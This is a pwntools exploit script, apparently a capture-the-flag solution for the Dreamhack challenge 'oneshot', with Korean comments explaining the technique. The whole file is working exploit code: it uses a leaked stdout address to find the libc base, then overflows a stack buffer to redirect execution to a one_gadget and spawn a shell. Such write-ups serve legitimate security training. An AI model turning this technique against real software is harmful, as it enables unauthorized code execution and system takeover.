# =====================================================================
# oneshot (Dreamhack) - stdout leak → libc base → one_gadget
# ---------------------------------------------------------------------
# 바이너리가 stdout(_IO_2_1_stdout_) 주소를 직접 출력해줌 → libc base 계산.
# msg[16] BOF: read(0, msg, 46) 로 check(size_t) 는 0 유지한 채 RET 덮기.
#   payload = 'a'*0x18 + p64(0)(check=0) + 'b'*8(SFP) + p64(one_gadget)
# one_gadget(0xf1147) 로 리턴해 execve("/bin/sh") 성립.
#   * 제공된 libc.so.6 기준 오프셋이며 실제 서버 libc 에 맞춰야 함.
# =====================================================================
from pwn import *
#p = process('./oneshot')
p = remote('host3.dreamhack.games', 20086)
e = ELF('./oneshot')
libc = ELF('./libc.so.6')

p.recvuntil(b': ')
stdout_base = int(p.recvline(), 16)
base = stdout_base - libc.symbols['_IO_2_1_stdout_']
print(hex(stdout_base))
print(hex(base))
onegadget_offset = 0xf1147
onegadget = onegadget_offset + base
print(hex(onegadget))
payload = b'a' * 0x18 + p64(0) +  b'b' * 8
payload += p64(onegadget)

p.sendlineafter(b': ', payload)
p.interactive()